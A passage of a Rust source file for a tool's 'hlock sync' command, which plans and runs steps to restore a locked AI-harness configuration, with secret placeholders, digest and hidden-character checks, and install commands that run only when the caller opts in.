//! `hlock sync`: rehydrate a locked harness setup (SPEC §7.8.5).
//!
//! Syncing is a [`Plan`] of [`Step`]s, each `satisfied` (already true here),
//! `auto` (hlock can do it), or `manual` (it needs the user, and the step says
//! exactly what to run and why). Planning is side-effect free; [`run_step`]
//! performs one `auto` step. Package-manager installs and model downloads are
//! only `auto` when the caller opts in (`install`, `pull`); otherwise they're
//! manual steps with the command to run.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use std::time::Duration;

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

use crate::capture::{host_port, locate_model, read_config, render_config, skill_digest};
use crate::error::{Error, Result};
use crate::fsutil;
use crate::lockfile::{Lockfile, Native, Runtime};
use crate::process::{self, Limits};
use crate::profiles::{probe_harness, probe_runtime, python_package_versions, Ctx, HarnessProfile, Registry};
use crate::secrets;

/// Where a sync materializes the setup.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct SyncOptions {
    /// Materialize into an isolated config root under this directory (the
    /// "virtual environment" `launch` uses). Default: `.hlock/env` next to the lock.
    pub prefix: Option<PathBuf>,
    /// Write into the user's real config root (`~/.claude`, …) instead of an
    /// isolated one. Only an explicit opt-in touches global config.
    pub in_place: bool,
    /// Materialize into a Docker build context: files land under `<dir>/home`.
    pub docker: Option<PathBuf>,
    /// Let hlock run package managers (npm, brew, uv, pip, install scripts).
    pub install: bool,
    /// Track whether an OS-mismatched install needs approval.
    ///
    /// When the lock recorded an install method native to another OS (e.g. Homebrew
    /// on macOS for a lock made on a Mac), hlock falls back to the profile's installer
    /// that works here, and marks the step so it needs this explicit approval: hlock
    /// runs something other than what the lock recorded. `--install` is still required
    /// (this is an install); this flag lets the cross-os step through.
    pub install_cross_os: bool,
    /// Let hlock download model weights through installed runtimes.
    pub pull: bool,
    /// Also fetch models a provider lists but no locked role uses.
    pub all_models: bool,
    /// Remove skills in the harness's skill directory that aren't in the lock.
    pub exact: bool,
    /// Write secrets as the harness's own environment references (profile
    /// `env-ref`) instead of their values, for a caller that passes the values in
    /// the harness's environment ([`secret_env`]). `hlock launch` sets it.
    pub inject: bool,
    /// More harnesses to install the lock's portable declared dependencies (skills, MCP
    /// servers, instruction files) into: `[target] also` in `harness.toml`.
    pub also: Vec<String>,
    /// Files whose hidden characters are let through (`--allow-hidden FILE`).
    pub allow_hidden: Vec<String>,
    /// Treat every executable the lock would run as approved (`--trust`): the caller has
    /// reviewed the lock some other way, and records the approvals.
    pub trust: bool,
    /// Write desktop apps' own config (`--apps`; `in_place` implies it): an app reads
    /// only its real config, so it can't be restored into an isolated root.
    pub apps: bool,
    /// `prefix` is the caller's default (a pulled lock's environment), not one the user
    /// named: it's dropped for an app lock, which plans against the app's real config.
    pub default_prefix: bool,
}

/// One concrete thing an `auto` step does.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(tag = "type", rename_all = "kebab-case")]
pub enum Action {
    /// Restore a vendored config file (whole, or only `pointers` merged into the target).
    /// Secrets missing from the environment are taken from `path`, else from `fallback`
    /// (the user's live config, when materializing into a prefix on the same machine).
    WriteConfig {
        path: PathBuf,
        vendored: PathBuf,
        format: String,
        pointers: Vec<String>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        fallback: Option<PathBuf>,
        /// Write secrets as this environment reference template instead of values.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        env_ref: Option<String>,
    },
    /// Copy a vendored directory (a skill) into place.
    CopyDir { from: PathBuf, to: PathBuf },
    /// Copy a file (an instruction file) into place.
    CopyFile { from: PathBuf, to: PathBuf },
    /// Fetch a skill from git at a commit.
    GitSkill { url: String, commit: String, subpath: String, to: PathBuf, name: String, scripts: Option<Vec<String>> },
    /// Run a command.
    Run { argv: Vec<String>, env: BTreeMap<String, String> },
    /// Move a path aside to `<path>.hlock-bak`.
    Remove { path: PathBuf },
    /// Replace hlock's decider hooks in a config file with `entries` (event → groups),
    /// and set the top-level keys in `set` (Cursor's `"version": 1`).
    WriteHooks {
        path: PathBuf,
        format: String,
        pointer: String,
        entries: Value,
        #[serde(default, skip_serializing_if = "serde_json::Map::is_empty")]
        set: serde_json::Map<String, Value>,
    },
    /// Write a file hlock owns (a decider plugin, Copilot's hook file).
    WriteFile { path: PathBuf, content: String },
    /// Fetch a declared dependency at its locked commit (through the shared git cache and
    /// the project's store), check its digest, and put it in place.
    FetchDep {
        entry: Box<crate::deps::Entry>,
        to: PathBuf,
        project: PathBuf,
        /// Files whose hidden characters are let through when it's fetched.
        #[serde(default, skip_serializing_if = "Vec::is_empty")]
        allow_hidden: Vec<String>,
        /// The lock let its hidden characters through (`scan = "allowed:critical"`).
        #[serde(default, skip_serializing_if = "std::ops::Not::not")]
        allowed: bool,
    },
    /// Set one MCP server in a harness's config.
    WriteMcp { dest: crate::deps::McpDest, name: String, entry: Value },
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(default)]
pub struct Step {
    pub id: String,
    /// `harness` | `plugin` | `config` | `skill` | `instructions` | `mcp` | `runtime` | `model` | `package` | `secret`
    pub kind: String,
    pub title: String,
    /// `satisfied` | `auto` | `manual`
    pub status: String,
    /// Why it's manual, or what satisfied it.
    pub reason: String,
    pub action: Option<Action>,
    /// The command to run by hand (manual steps), or the one `action` runs.
    pub command: Option<String>,
    /// A command that confirms the step worked.
    pub verify: Option<String>,
    /// Not needed for the locked roles (e.g. extra models a provider lists).
    pub optional: bool,
    pub size_bytes: Option<u64>,
    /// `apps`: the step writes a desktop app's own config, which needs `--apps`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub needs: Option<String>,
}

impl Default for Step {
    fn default() -> Self {
        Step {
            id: String::new(),
            kind: String::new(),
            title: String::new(),
            status: "satisfied".into(),
            reason: String::new(),
            action: None,
            command: None,
            verify: None,
            optional: false,
            size_bytes: None,
            needs: None,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct Plan {
    pub harness: String,
    pub harness_name: String,
    /// The command that starts the harness (`claude`, `pi`, …).
    pub binary: Option<String>,
    pub version: Option<String>,
    /// `home` (the user's real config), `prefix`, or `docker`.
    pub mode: String,
    /// The config root this plan writes into.
    pub root: PathBuf,
    /// Environment that points the harness at `root` (empty in `home` mode).
    pub isolation: BTreeMap<String, String>,
    /// In `prefix` mode, the directory isolated roots live under, for display
    /// (relative to the project when it's inside it).
    pub prefix: Option<String>,
    /// In `prefix` mode, this harness's own directory under the prefix, which
    /// [`ignore_env`] marks as not for version control.
    pub env: Option<PathBuf>,
    pub steps: Vec<Step>,
    /// Things to know about the plan that aren't steps (what `[target] also` leaves out).
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub notes: Vec<String>,
    /// What the lock would run here, each with its trust status (`specs/audit.md` §4).
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub executables: Vec<crate::trust::Executable>,
    /// The harness is a desktop app (`kind = "app"`): its config is written only with `--apps`.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub app: bool,
    /// Desktop apps (by name) whose config steps need `--apps`.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub apps: Vec<String>,
    /// How each desktop app this plan writes picks up the change, by app name
    /// (`restart`, `auto`; `[app] reload` in its profile).
    #[serde(skip_serializing_if = "BTreeMap::is_empty")]
    pub reload: BTreeMap<String, String>,
}

impl Plan {
    pub fn count(&self, status: &str) -> usize {
        self.steps.iter().filter(|s| s.status == status && !s.optional).count()
    }

    /// The `hlock sync` and `hlock check` commands that target the same place as this plan.
    pub fn commands(&self) -> (String, String) {
        match (self.mode.as_str(), &self.prefix) {
            ("prefix", Some(p)) => {
                let p = shell_join(std::slice::from_ref(p));
                (format!("hlock sync --prefix {p}"), format!("hlock check --prefix {p}"))
            }
            ("docker", _) => ("hlock sync --docker".into(), "hlock check".into()),
            _ if self.app => ("hlock sync --apps".into(), "hlock check".into()),
            _ => ("hlock sync --in-place".into(), "hlock check".into()),
        }
    }
}

// --------------------------------------------------------------------------- //
// Placeholders
// --------------------------------------------------------------------------- //

const PH_OPEN: &str = "${HLOCK_SECRET_";

/// Secret placeholder names in a string.
pub(crate) fn placeholders(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = s;
    while let Some(i) = rest.find(PH_OPEN) {
        let after = &rest[i + 2..];
        match after.find('}') {
            Some(j) => {
                out.push(after[..j].to_string());
                rest = &after[j + 1..];
            }
            None => break,
        }
    }
    out
}

fn collect_placeholders(v: &Value, out: &mut BTreeSet<String>) {
    match v {
        Value::String(s) => out.extend(placeholders(s)),
        Value::Array(a) => a.iter().for_each(|x| collect_placeholders(x, out)),
        Value::Object(m) => m.values().for_each(|x| collect_placeholders(x, out)),
        _ => {}
    }
}

/// Looks a placeholder's value up ([`secrets::lookup`] in practice).
pub(crate) type Resolve<'a> = &'a dyn Fn(&str) -> Option<String>;

/// Fill placeholders from `resolve`, else keep the target's existing value
/// at the same place (so a sync never overwrites a real secret with a
/// placeholder). Returns the names still missing.
fn fill(desired: &Value, actual: Option<&Value>, resolve: Resolve, missing: &mut BTreeSet<String>) -> Value {
    match desired {
        Value::String(s) if s.contains(PH_OPEN) => {
            let mut out = s.clone();
            let mut unfilled = Vec::new();
            for name in placeholders(s) {
                match resolve(&name).filter(|v| !v.is_empty()) {
                    Some(v) => out = out.replace(&format!("${{{name}}}"), &v),
                    None => unfilled.push(name),
                }
            }
            if unfilled.is_empty() {
                return Value::String(out);
            }
            match actual.and_then(Value::as_str) {
                // a placeholder or a harness's reference to one (`{env:HLOCK_SECRET_…}`) isn't a value
                Some(a) if !a.contains(secrets::PREFIX) && !a.is_empty() => Value::String(a.to_string()),
                _ => {
                    missing.extend(unfilled);
                    Value::String(out)
                }
            }
        }
        Value::Object(m) => {
            let am = actual.and_then(Value::as_object);
            Value::Object(m.iter().map(|(k, v)| (k.clone(), fill(v, am.and_then(|a| a.get(k)), resolve, missing))).collect())
        }
        Value::Array(items) => {
            let aa = actual.and_then(Value::as_array);
            Value::Array(items.iter().enumerate().map(|(i, v)| fill(v, aa.and_then(|a| a.get(i)), resolve, missing)).collect())
        }
        other => other.clone(),
    }
}

pub(crate) fn set_pointer(root: &mut Value, ptr: &str, v: Value) {
    if ptr.is_empty() {
        *root = v;
        return;
    }
    let parts: Vec<String> = ptr.trim_start_matches('/').split('/').map(|p| p.replace("~1", "/").replace("~0", "~")).collect();
    let mut cur = root;
    for (i, part) in parts.iter().enumerate() {
        if !cur.is_object() {
            *cur = json!({});
        }
        let obj = cur.as_object_mut().expect("object");
        if i == parts.len() - 1 {
            obj.insert(part.clone(), v);
            return;
        }
        cur = obj.entry(part.clone()).or_insert_with(|| json!({}));
    }
}

/// Merge `b` under `a`: keys missing from `a` come from `b` (used to combine the
/// target's existing values with the live config's when filling secrets).
fn overlay(a: Option<Value>, b: Option<Value>) -> Option<Value> {
    match (a, b) {
        (Some(Value::Object(mut am)), Some(Value::Object(bm))) => {
            for (k, bv) in bm {
                let merged = overlay(am.remove(&k), Some(bv));
                if let Some(v) = merged {
                    am.insert(k, v);
                }
            }
            Some(Value::Object(am))
        }
        (Some(Value::String(s)), b) if s.contains(secrets::PREFIX) => b.or(Some(Value::String(s))),
        (Some(a), _) => Some(a),
        (None, b) => b,
    }
}

/// The value each single-placeholder string in `desired` took in `filled`
/// (`"Bearer ${HLOCK_SECRET_X}"` → `"Bearer abc"` gives `X = abc`).
fn extract(desired: &Value, filled: &Value, out: &mut BTreeMap<String, String>) {
    match (desired, filled) {
        (Value::String(d), Value::String(f)) => {
            if let [name] = placeholders(d).as_slice() {
                let (pre, post) = d.split_once(&format!("${{{name}}}")).unwrap_or_default();
                if !f.contains(PH_OPEN) && f.len() > pre.len() + post.len() && f.starts_with(pre) && f.ends_with(post) {
                    out.insert(name.clone(), f[pre.len()..f.len() - post.len()].to_string());
                }
            }
        }
        (Value::Object(d), Value::Object(f)) => d.iter().for_each(|(k, v)| if let Some(x) = f.get(k) { extract(v, x, out) }),
        (Value::Array(d), Value::Array(f)) => d.iter().zip(f).for_each(|(a, b)| extract(a, b, out)),
        _ => {}
    }
}

/// Placeholders rewritten as the harness's environment references.
fn to_refs(v: &Value, template: &str) -> Value {
    match v {
        Value::String(s) if s.contains(PH_OPEN) => {
            Value::String(placeholders(s).iter().fold(s.clone(), |acc, n| acc.replace(&format!("${{{n}}}"), &secrets::env_ref(template, n))))
        }
        Value::Object(m) => Value::Object(m.iter().map(|(k, x)| (k.clone(), to_refs(x, template))).collect()),
        Value::Array(a) => Value::Array(a.iter().map(|x| to_refs(x, template)).collect()),
        other => other.clone(),
    }
}

/// What a `WriteConfig` would produce.
pub(crate) struct Desired {
    pub doc: Value,
    /// Secrets with no value.
    pub missing: BTreeSet<String>,
    /// With `env_ref`: the values the references stand for, to pass in the environment.
    pub values: BTreeMap<String, String>,
    /// The file carries secrets (so it's written for its owner only).
    pub has_secrets: bool,
    /// Every secret placeholder the vendored file holds.
    pub placeholders: BTreeSet<String>,
}

/// The file contents a `WriteConfig` would produce. With `env_ref`, secrets are
/// written as references, and their values (from `resolve`, else the live config)
/// come back in `values`.
fn desired_config(vendored: &Path, format: &str, pointers: &[String], target: &Path, fallback: Option<&Path>, resolve: Resolve, env_ref: Option<&str>) -> Result<Desired> {
    let src_fmt = if pointers.is_empty() { if format == "jsonc" { "json" } else { format } } else { "json" };
    let desired = read_config(vendored, src_fmt)?.ok_or_else(|| Error::Lockfile(format!("vendored file missing: {}", vendored.display())))?;
    let actual = read_config(target, format).ok().flatten();
    let live = fallback.and_then(|f| read_config(f, format).ok().flatten());
    // a target written with references holds no values to keep
    let secrets_from = if env_ref.is_some() { live } else { overlay(actual.clone(), live) };
    let mut all = BTreeSet::new();
    collect_placeholders(&desired, &mut all);
    let mut d = Desired { doc: Value::Null, missing: BTreeSet::new(), values: BTreeMap::new(), has_secrets: !all.is_empty(), placeholders: all.clone() };
    let produce = |sub: &Value, cur: Option<&Value>, d: &mut Desired| -> Value {
        let filled = fill(sub, cur, resolve, &mut d.missing);
        match env_ref {
            Some(tpl) => {
                extract(sub, &filled, &mut d.values);
                to_refs(sub, tpl)
            }
            None => filled,
        }
    };
    if pointers.is_empty() {
        d.doc = produce(&desired, secrets_from.as_ref(), &mut d);
    } else {
        let mut out = actual.clone().filter(Value::is_object).unwrap_or_else(|| json!({}));
        for p in pointers {
            if let Some(sub) = desired.get(p) {
                let cur = secrets_from.as_ref().and_then(|a| a.pointer(p));
                let v = produce(sub, cur, &mut d);
                set_pointer(&mut out, p, v);
            }
        }
        d.doc = out;
    }
    if env_ref.is_some() {
        d.missing = all.into_iter().filter(|n| !d.values.contains_key(n)).collect();
    }
    Ok(d)
}

/// Resolve placeholders through [`secrets::lookup`] in `ctx`.
fn resolver(ctx: &Ctx) -> impl Fn(&str) -> Option<String> + '_ {
    move |n: &str| secrets::lookup(n, ctx).map(|f| f.value)
}

// --------------------------------------------------------------------------- //
// Targets
// --------------------------------------------------------------------------- //

/// The context a plan writes into, and the environment that selects it. With
/// neither `docker` nor `prefix` set, that's the user's real config (`home` mode).
pub(crate) fn target_ctx(profile: &HarnessProfile, ctx: &Ctx, opts: &SyncOptions) -> (Ctx, String, BTreeMap<String, String>) {
    let mut t = ctx.clone();
    let mut iso = BTreeMap::new();
    // `{app-config}` reads these: with a relocated home they'd still name the real directory
    let relocate_home = |t: &mut Ctx, home: PathBuf| {
        t.home = home;
        for var in ["XDG_CONFIG_HOME", "APPDATA"] {
            t.env.remove(var);
        }
    };
    if let Some(dir) = &opts.docker {
        relocate_home(&mut t, dir.join("home"));
        if let Some(var) = &profile.config_root.env {
            t.env.remove(var);
        }
        return (t, "docker".into(), iso);
    }
    if let Some(prefix) = &opts.prefix {
        let base = env_dir(profile, prefix, ctx);
        let root = match &profile.config_root.suffix {
            Some(sfx) => base.join("xdg").join(sfx),
            None => base.join("config"),
        };
        match profile.isolation_env(&root) {
            Some((var, value)) => {
                t.env.insert(var.clone(), value.to_string_lossy().into_owned());
                iso.insert(var, value.to_string_lossy().into_owned());
            }
            None => {
                relocate_home(&mut t, base.join("home"));
                iso.insert("HOME".into(), t.home.to_string_lossy().into_owned());
            }
        }
        return (t, "prefix".into(), iso);
    }
    (t, "home".into(), iso)
}

/// A harness's own directory under an isolated-environment prefix.
pub(crate) fn env_dir(profile: &HarnessProfile, prefix: &Path, ctx: &Ctx) -> PathBuf {
    let base = if prefix.is_absolute() { prefix.to_path_buf() } else { ctx.cwd.join(prefix) };
    base.join(&profile.id)
}

/// Create an isolated environment directory with a `.gitignore` that keeps all of it
/// out of version control: it's restored from the lock, and holds filled-in secrets
/// and the harness's own state. An existing `.gitignore` is left alone.
pub fn ignore_env(dir: &Path) -> Result<()> {
    std::fs::create_dir_all(dir)?;
    let ignore = dir.join(".gitignore");
    if !ignore.exists() {
        std::fs::write(ignore, "# hlock's isolated harness environment, restored from the lock; not for version control\n*\n")?;
    }
    Ok(())
}

/// Expand a lock's portable path (`{root}/…`, `~/…`, relative) for a target.
fn expand(p: &str, root: &Path, t: &Ctx) -> PathBuf {
    t.expand(p, Some(root))
}

/// Why a vendored copy can't be placed: it doesn't match its digest in the lock, so it was
/// edited after it was pinned (approvals and the scan exception are keyed to that digest).
pub(crate) fn tampered(from: &Path, want: Option<&String>) -> Option<String> {
    let want = want?;
    match crate::deps::content_digest(from) {
        Ok(have) if &have == want => None,
        _ => Some(format!("its vendored copy {} doesn't match its digest in the lock: it was edited after it was pinned (hlock audit shows it)", from.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default())),
    }
}

/// Why content can't be placed: critical hidden characters the lock didn't let through
/// (`scan = "allowed:critical"`) and `--allow-hidden` doesn't cover.
fn hidden(path: &Path, label: &str, scan: Option<&str>, opts: &SyncOptions) -> Option<String> {
    if crate::audit::allowed(scan) {
        return None;
    }
    let f = crate::scan::scan_path(path, label);
    let bad: Vec<&crate::scan::Finding> = f.iter().filter(|x| x.severity == crate::scan::Severity::Critical && !crate::audit::allows(&opts.allow_hidden, x)).collect();
    let first = bad.first()?;
    Some(format!(
        "it has {} character{} that hide text from a reviewer ({}); refusing to place it. Clean it with `hlock audit --strip`, or pass --allow-hidden {}",
        bad.len(),
        if bad.len() == 1 { "" } else { "s" },
        first.label(),
        fsutil::shell_quote(&first.file)
    ))
}

/// A step hlock won't do automatically because the lock asks for something unsafe: a
/// manual step saying why. A lock may come from someone else (`hlock pull`).
fn refused(id: String, kind: &str, title: String, why: String) -> Step {
    Step { id, kind: kind.into(), title, status: "manual".into(), reason: format!("{why}; refusing to write it automatically"), ..Default::default() }
}

/// A lock's vendored path, when it's a relative path inside the lock's directory.
fn vendored_path(lock_dir: &Path, rel: &str) -> Option<PathBuf> {
    let p = lock_dir.join(rel);
    (fsutil::safe_rel(rel) && fsutil::within(lock_dir, &p)).then_some(p)
}

/// Whether `p` is strictly under one of `dirs` (never one of them itself). Checks `p`'s
/// resolved parent rather than following a symlink at `p` itself, so a symlinked skill
/// directory (e.g. `~/.claude/skills/foo -> ~/.agents/skills/foo`) is allowed while
/// traversal and symlinked parent directories escaping `dirs` are still rejected. A
/// symlink at `p` must lead to a skill (a directory with a `SKILL.md`), or nowhere (a
/// dangling link, which sync replaces): a link to `/etc` or another project isn't one.
fn under_any(p: &Path, dirs: &[PathBuf]) -> bool {
    let norm = fsutil::normalize(&fsutil::absolute(p));
    let Some(parent) = norm.parent().filter(|_| norm.file_name().is_some()) else {
        return false;
    };
    let parent_real = fsutil::resolve(parent);
    if !dirs.iter().any(|dir| parent_real.starts_with(fsutil::resolve(dir))) {
        return false;
    }
    let is_link = std::fs::symlink_metadata(&norm).is_ok_and(|m| m.file_type().is_symlink());
    !is_link || links_to_skill_or_nothing(&norm)
}

/// Whether the symlink `link` leads to a skill directory, or to nothing at all.
fn links_to_skill_or_nothing(link: &Path) -> bool {
    match std::fs::metadata(link) {
        Ok(m) => m.is_dir() && std::fs::metadata(link.join("SKILL.md")).is_ok_and(|m| m.is_file()),
        Err(e) => e.kind() == std::io::ErrorKind::NotFound,
    }
}

/// A skill's `git+<url>@<commit>#path=<subpath>` source, split.
fn split_git_source(src: &str) -> (&str, &str, &str) {
    let (url_commit, sub) = src.split_once("#path=").unwrap_or((src, ""));
    let (url, commit) = url_commit.rsplit_once('@').filter(|(u, _)| u.contains("://") || u.contains(':')).unwrap_or((url_commit, "HEAD"));
    (url, commit, sub)
}

/// Why a skill's git source can't be fetched automatically, if it can't: the URL must
/// be http(s), ssh or git (or `host:path`), the commit a hash or a plain ref, and the
/// subpath relative and inside the clone.
fn git_source_problem(url: &str, commit: &str, sub: &str) -> Option<String> {
    let scheme_ok = ["https://", "http://", "ssh://", "git://"].iter().any(|s| url.starts_with(s));
    let scp_ok = !url.contains("://") && !url.contains("::") && url.split_once(':').is_some_and(|(host, _)| !host.is_empty() && !host.contains('/'));
    if url.starts_with('-') || url.chars().any(|c| c.is_control() || c.is_whitespace()) || !(scheme_ok || scp_ok) {
        return Some(format!("refusing to fetch: {url:?} isn't an http(s), ssh or git URL"));
    }
    if !fsutil::plain_token(commit) {
        return Some(format!("refusing to fetch: the commit {commit:?} isn't a hash or plain ref"));
    }
    if !sub.is_empty() && !fsutil::safe_rel(sub) {
        return Some(format!("refusing to fetch: the path {sub:?} isn't relative to the repository"));
    }
    None
}

pub(crate) fn lock_dir_of(lock_path: &Path, ctx: &Ctx) -> PathBuf {
    match lock_path.parent().filter(|p| !p.as_os_str().is_empty()) {
        Some(p) if p.is_absolute() => p.to_path_buf(),
        Some(p) => ctx.cwd.join(p),
        None => ctx.cwd.clone(),
    }
}

/// A path for display: `~/…` under the home directory, relative under the project.
pub(crate) fn pretty(p: &Path, ctx: &Ctx) -> String {
    if let Ok(rel) = p.strip_prefix(&ctx.cwd) {
        return rel.to_string_lossy().into_owned();
    }
    if let Ok(rel) = p.strip_prefix(&ctx.home) {
        return format!("~/{}", rel.to_string_lossy());
    }
    p.to_string_lossy().into_owned()
}

pub(crate) fn shell_join(argv: &[String]) -> String {
    fsutil::shell_join(argv)
}

/// Why a package name or version from a lock can't go into an install command, if it
/// can't: each must be a [`fsutil::plain_token`] (no shell syntax, no leading `-`).
pub(crate) fn install_values_problem(package: Option<&str>, version: Option<&str>) -> Option<String> {
    [("package", package), ("version", version)]
        .into_iter()
        .find_map(|(what, v)| v.filter(|v| !fsutil::plain_token(v)).map(|v| format!("refusing to install: the {what} {v:?} has characters that aren't allowed (letters, digits and ._:/@+- only, not starting with '-')")))
}

/// The OS an install method is native to, or `None` for methods that work anywhere
/// (`npm`, `pip`, `uv-tool`, `script` and downloads). `brew`/`brew-cask` are macOS;
/// `winget`, `scoop` and `choco` are Windows. A method recorded in a lock that isn't
/// native to the machine hlock syncs on is handled through a native alternative instead.
pub(crate) fn method_os(method: &str) -> Option<&'static str> {
    match method {
        "brew" | "brew-cask" => Some("macos"),
        "winget" | "scoop" | "choco" => Some("windows"),
        _ => None,
    }
}

/// The command that installs a package by method, or `None` for app/manual installs
/// (and for a package or version that isn't a plain token). A script's `{version}` is
/// substituted shell-quoted.
pub(crate) fn install_command(method: &str, package: Option<&str>, version: Option<&str>, script: Option<&str>) -> Option<Vec<String>> {
    if install_values_problem(package, version).is_some() {
        return None;
    }
    let v = |sep: &str| version.map(|v| format!("{sep}{v}")).unwrap_or_default();
    match (method, package) {
        ("npm", Some(p)) => Some(vec!["npm".into(), "install".into(), "-g".into(), format!("{p}{}", v("@"))]),
        ("brew", Some(p)) => Some(vec!["brew".into(), "install".into(), p.into()]),
        ("brew-cask", Some(p)) => Some(vec!["brew".into(), "install".into(), "--cask".into(), p.into()]),
        ("uv-tool", Some(p)) => Some(vec!["uv".into(), "tool".into(), "install".into(), format!("{p}{}", v("=="))]),
        ("pip", Some(p)) => Some(vec!["python3".into(), "-m".into(), "pip".into(), "install".into(), format!("{p}{}", v("=="))]),
        ("script", _) => script.map(|s| vec!["sh".into(), "-c".into(), s.replace("{version}", &version.map(fsutil::shell_quote).unwrap_or_default())]),
        _ => None,
    }
}

/// Split a lock `source` (`npm:pkg@1.2`, `brew-cask:claude-code@2.1`, `script@0.20`) into method and package.
fn parse_source(src: &str) -> (String, Option<String>) {
    match src.split_once(':') {
        Some((m, rest)) if !m.contains('@') => {
            let pkg = if m == "pypi" {
                rest.split("==").next().unwrap_or(rest).to_string()
            } else {
                let (scope, body) = rest.strip_prefix('@').map(|b| ("@", b)).unwrap_or(("", rest));
                format!("{scope}{}", body.split('@').next().unwrap_or(body))
            };
            (if m == "pypi" { "pip".into() } else { m.to_string() }, Some(pkg))
        }
        _ => (src.split('@').next().unwrap_or(src).to_string(), None),
    }
}

fn install_step(id: String, kind: &str, what: &str, version: Option<&str>, source: Option<&str>, profile_install: &[crate::profiles::InstallMethod], opts: &SyncOptions, verify: Option<String>, ctx: &Ctx) -> Step {
    let (method, package) = source.map(parse_source).unwrap_or_default();
    let vtxt = version.map(|v| format!(" {v}")).unwrap_or_default();
    if let Some(why) = install_values_problem(package.as_deref(), version) {
        return Step { id, kind: kind.into(), title: format!("Install {what}{vtxt}"), status: "manual".into(), reason: why, verify, ..Default::default() };
    }
    let os = ctx.os();
    let script = profile_install.iter().find(|m| m.method == "script").and_then(|m| m.command.clone());
    // An install method that belongs to another OS can't run here (Homebrew casks are
    // macOS; winget/scoop/choco are Windows). When the lock recorded one of those, install
    // through the profile's installer that's native to this machine instead, and flag the
    // step so it needs an extra approval: hlock runs something other than what the lock
    // recorded.
    let cross_os = source.is_some() && method_os(&method).is_some_and(|m| m != os);
    let (method, package) = if cross_os {
        let native: Vec<&crate::profiles::InstallMethod> = profile_install.iter().filter(|m| method_os(&m.method).is_none_or(|mo| mo == os)).collect();
        // prefer a native installer whose tool is already here, so hlock can auto-install it
        native.iter().find_map(|m| install_command(&m.method, m.package.as_deref(), version, m.command.as_deref())
            .filter(|a| ctx.which(&a[0]).is_some()).map(|_| (m.method.clone(), m.package.clone())))
            .or_else(|| native.iter().find_map(|m| install_command(&m.method, m.package.as_deref(), version, m.command.as_deref()).map(|_| (m.method.clone(), m.package.clone()))))
            .unwrap_or((method, package))
    } else {
        (method, package)
    };
    let manual_hint = profile_install.iter().find(|m| (m.method == method || m.method == "app" || m.method == "manual") && method_os(&m.method).is_none_or(|mo| mo == os)).and_then(|m| m.command.clone());
    let mut argv = install_command(&method, package.as_deref(), version, script.as_deref());
    if argv.is_none() {
        // neither the recorded method nor the native one can be scripted on this OS; fall
        // back to the profile's first scriptable method that's usable here and on PATH
        argv = profile_install.iter().filter(|m| method_os(&m.method).is_none_or(|mo| mo == os)).find_map(|m| install_command(&m.method, m.package.as_deref(), version, m.command.as_deref()).filter(|a| ctx.which(&a[0]).is_some()));
    }
    let mut step = Step { id, kind: kind.into(), title: format!("Install {what}{vtxt}"), verify, ..Default::default() };
    match argv {
        Some(a) => {
            step.command = Some(if a[0] == "sh" && a.len() == 3 { a[2].clone() } else { shell_join(&a) });
            let tool_ok = ctx.which(&a[0]).is_some();
            // an installer that differs from what the lock recorded (cross-os) needs both
            // --install and --install-cross-os; a plain package install needs only --install
            let gated = if cross_os { !(opts.install && opts.install_cross_os) } else { !opts.install };
            if tool_ok && !gated {
                step.status = "auto".into();
                step.action = Some(Action::Run { argv: a, env: BTreeMap::new() });
            } else {
                step.status = "manual".into();
                step.reason = if !tool_ok {
                    format!("needs `{}`, which isn't on PATH", a[0])
                } else if cross_os {
                    format!("the lock installed {} another way; here it's installed with `{}`. Cross-os installs run only with --install --install-cross-os", what, step.command.as_deref().unwrap_or(""))
                } else {
                    "package installs run only with --install".into()
                };
                if method == "brew" || method == "brew-cask" {
                    step.reason.push_str("; Homebrew installs the current version, which may differ from the pin");
                }
            }
        }
        None => {
            step.status = "manual".into();
            step.command = manual_hint;
            step.reason = format!("{what} is installed by hand");
        }
    }
    step
}

/// The command that installs a declared `[environment]` package by installer method.
/// `apt` needs root, so it's prefixed with `sudo` (hlock still won't run it itself).
fn env_install_command(method: &str, package: &str) -> Option<Vec<String>> {
    match method {
        "apt" => Some(vec!["sudo".into(), "apt-get".into(), "install".into(), "-y".into(), package.into()]),
        "brew" => Some(vec!["brew".into(), "install".into(), package.into()]),
        "pip" => Some(vec!["python3".into(), "-m".into(), "pip".into(), "install".into(), package.into()]),
        "npm" => Some(vec!["npm".into(), "install".into(), "-g".into(), package.into()]),
        "cargo" => Some(vec!["cargo".into(), "install".into(), package.into()]),
        "go" => Some(vec!["go".into(), "install".into(), format!("{package}@latest")]),
        _ => None,
    }
}

/// A declared `[environment]` as sync steps: the package lists installable through the
/// harness-independent installers (`pip`, `npm`, `brew`, `cargo`, `go` — automatic under
/// `--install`; `apt` system packages and the pinned `[[environment.binaries]]` downloads
/// are verified but left for a human or the meta harness, so hlock never writes to an
/// absolute system path itself). Anything it can't do deterministically is a manual step
/// that points at `hlock meta run install`, the agentic fallback.
fn env_steps(lock: &Lockfile, opts: &SyncOptions, ctx: &Ctx) -> Vec<Step> {
    let mut steps = Vec::new();
    let os = ctx.os();
    for (installer, packages) in lock.environment.lists() {
        for pkg in packages {
            let id = format!("env:{installer}:{pkg}");
            let title = format!("Install {pkg} via {installer}");
            // `apt` is Linux and `brew` is macOS; the language installers (`pip`, `npm`,
            // `cargo`, `go`) work on any OS, where they exist
            let native = !((installer == "apt" && os != "linux") || (installer == "brew" && os != "macos"));
            if !native {
                steps.push(Step {
                    id, kind: "package".into(), title, status: "manual".into(),
                    reason: format!("declared for {installer}, which isn't on {os}; install it by hand, or let the meta harness: `hlock meta run install`"),
                    ..Default::default()
                });
                continue;
            }
            let Some(argv) = env_install_command(installer, pkg) else {
                steps.push(Step {
